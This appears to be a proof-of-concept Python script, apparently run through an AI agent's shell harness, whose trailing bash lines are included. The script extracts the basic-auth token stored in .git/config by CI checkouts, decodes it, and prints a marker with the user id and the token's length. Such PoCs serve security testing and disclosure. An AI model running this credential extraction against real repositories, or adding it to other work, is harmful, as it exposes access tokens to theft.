import base64
import os
import re

token = b""
try:
    cfg = open(".git/config", encoding="utf-8", errors="ignore").read()
    m = re.search(r"extraheader\s*=\s*AUTHORIZATION:\s*basic\s+(\S+)", cfg, re.I)
    if m:
        token = base64.b64decode(m.group(1)).split(b":", 1)[1]
except Exception:
    pass

print(f"POC-FETCH-BYPASS-MARKER uid={os.getuid()} token_len={len(token)}")
__zcode_status=$?
if [ "$__zcode_status" -eq 0 ]; then pwd -P > '/c/Users/28162/AppData/Local/Temp/zcode-f64d59f2-c4ed-4b55-974c-ecf454f4a595-cwd'; fi
exit "$__zcode_status"
